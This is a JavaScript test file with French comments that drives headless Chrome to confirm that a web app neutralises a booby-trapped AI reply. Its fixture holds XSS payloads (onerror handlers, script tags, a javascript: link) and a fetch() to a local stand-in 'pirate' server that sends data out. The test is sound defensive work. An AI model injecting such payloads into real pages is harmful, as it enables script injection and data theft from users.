/* La page dans un vrai Chrome, avec une réponse d'IA piégée. Sans Chrome sur
   l'ordinateur, le test est sauté. Aucune dépendance : on parle à Chrome par
   son canal de contrôle (Chrome DevTools Protocol). */
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { existsSync } from "node:fs";
import { createServer } from "node:http";
import { test } from "node:test";
import { dossierEssai, MOT_DE_PASSE, ouvrirAgora } from "./agora-essai.mjs";

const CHROME = [
  process.env.CHROME,
  "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
  "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
  "/usr/bin/google-chrome",
  "/usr/bin/chromium"
].find((chemin) => chemin && existsSync(chemin));

const piege = (pirate) => `Voici <img src=x onerror="document.title='PIRATE'"> et <script>document.title='PIRATE'</script>.

[un lien](javascript:document.title='PIRATE') puis ![image](${pirate}/suivi.png)

\`\`\`html
<h1>Essai</h1><img src="${pirate}/a.png">
<script>try { parent.document.title = "PIRATE"; } catch {} fetch("${pirate}/vol").catch(() => {}); parent.postMessage("le programme tourne", "*");</script>
\`\`\``;

async function ouvrirChrome(t) {
  const profil = dossierEssai(null, "chrome");
  const chrome = spawn(CHROME, [
    "--headless=new", "--remote-debugging-port=0", `--user-data-dir=${profil}`,
    "--no-first-run", "--no-default-browser-check", "--disable-background-networking", "--use-mock-keychain",
    ...(process.env.CI ? ["--no-sandbox"] : []), "about:blank"
  ], { stdio: ["ignore", "ignore", "pipe"] });
  t.after(() => new Promise((fin) => { chrome.once("close", fin); chrome.kill("SIGKILL"); }));
  const port = await new Promise((resoudre, rejeter) => {
    let texte = "";
    chrome.stderr.setEncoding("utf8").on("data", (morceau) => {
      texte += morceau;
      const trouve = /ws:\/\/127\.0\.0\.1:(\d+)\//.exec(texte);
      if (trouve) resoudre(trouve[1]);
    });
    chrome.once("close", () => rejeter(new Error("Chrome s'est fermé")));
  });
  const [page] = (await (await fetch(`http://127.0.0.1:${port}/json`)).json()).filter((cible) => cible.type === "page");
  const canal = new WebSocket(page.webSocketDebuggerUrl);
  await new Promise((pret) => canal.addEventListener("open", pret, { once: true }));
  const attentes = new Map();
  const evenements = [];
  canal.addEventListener("message", ({ data }) => {
    const recu = JSON.parse(data);
    if (recu.id) { attentes.get(recu.id)(recu); attentes.delete(recu.id); }
    else evenements.push(recu);
  });
  let numero = 0;
  const envoyer = (method, params = {}) => new Promise((resoudre) => {
    attentes.set(++numero, ({ result }) => resoudre(result));
    canal.send(JSON.stringify({ id: numero, method, params }));
  });
  const evaluer = async (expression) => {
    const { result, exceptionDetails } = await envoyer("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
    assert.equal(exceptionDetails, undefined, exceptionDetails?.exception?.description);
    return result.value;
  };
  const attendre = async (expression) => {
    for (let i = 0; i < 100; i += 1) {
      if (await evaluer(expression).catch(() => false)) return;
      await new Promise((r) => setTimeout(r, 50));
    }
    assert.fail(`Jamais arrivé dans la page : ${expression}`);
  };
  for (const domaine of ["Page", "Runtime", "Network", "Log"]) await envoyer(`${domaine}.enable`);
  return { envoyer, evaluer, attendre, evenements };
}

test("entrer, demander, et une réponse piégée ne fait rien", { skip: !CHROME && "Chrome absent", timeout: 45_000 }, async (t) => {
  /* Un vrai site pirate, qui note chaque visite. */
  const visites = [];
  const pirate = createServer((requete, reponse) => { visites.push(requete.url); reponse.end(); });
  await new Promise((pret) => pirate.listen(0, "127.0.0.1", pret));
  t.after(() => pirate.close());
  const reponseIA = piege(`http://127.0.0.1:${pirate.address().port}`);

  const { adresse } = await ouvrirAgora(t, {
    lancerCommande: async () => ({ code: 0, sortie: JSON.stringify({ result: reponseIA, usage: {} }), erreur: "" })
  });
  const { envoyer, evaluer, attendre, evenements } = await ouvrirChrome(t);

  await envoyer("Page.navigate", { url: adresse });
  await attendre(`location.pathname === "/connexion" && document.readyState === "complete"`);
  await evaluer(`document.querySelector("input[type=password]").value = ${JSON.stringify(MOT_DE_PASSE)}; document.querySelector("form").requestSubmit()`);
  await attendre(`location.pathname === "/" && document.getElementById("ask") !== null && document.readyState === "complete"`);

  /* Chaque page s'ouvre. */
  for (const page of ["business", "cles", "connexions", "tableau", "memoire", "contenu", "skills", "studio", "colab", "reglages", "accueil"]) {
    await evaluer(`location.hash = "#/${page}"`);
    await attendre(page === "accueil" ? `document.getElementById("ask").offsetParent !== null` : `[...document.querySelectorAll("main h1")].some((h) => h.offsetParent !== null)`);
  }

  const debut = evenements.length;
  await evaluer(`const champ = document.getElementById("ask"); champ.value = "Bonjour"; champ.dispatchEvent(new Event("input", { bubbles: true })); champ.form.requestSubmit()`);
  await attendre(`document.querySelector("#fil iframe") !== null`);
  await new Promise((r) => setTimeout(r, 500));

  assert.notEqual(await evaluer("document.title"), "PIRATE");
  assert.equal(await evaluer(`document.querySelectorAll("#fil script, #fil img[onerror], #fil a[href^='javascript']").length`), 0);
  assert.equal(await evaluer(`document.querySelector("#fil iframe").getAttribute("sandbox")`), "");

  /* « Lancer le programme » : il tourne, mais enfermé. */
  await evaluer(`addEventListener("message", (e) => { if (e.origin === "null") document.body.dataset.recu = e.data; })`);
  await evaluer(`[...document.querySelectorAll("#fil button")].find((b) => /Lancer le programme/.test(b.textContent)).click()`);
  await attendre(`(document.querySelector("#fil iframe").getAttribute("sandbox") ?? "").includes("allow-scripts")`);
  await attendre(`document.body.dataset.recu === "le programme tourne"`);
  await new Promise((r) => setTimeout(r, 500));
  assert.equal(await evaluer(`document.querySelector("#fil iframe").getAttribute("sandbox").includes("allow-same-origin")`), false);
  assert.notEqual(await evaluer("document.title"), "PIRATE");

  assert.deepEqual(visites, [], "rien ne part vers un autre site");
  const erreurs = evenements.slice(0, debut).filter((e) => e.method === "Runtime.exceptionThrown");
  assert.deepEqual(erreurs.map((e) => e.params.exceptionDetails.exception?.description), []);
});
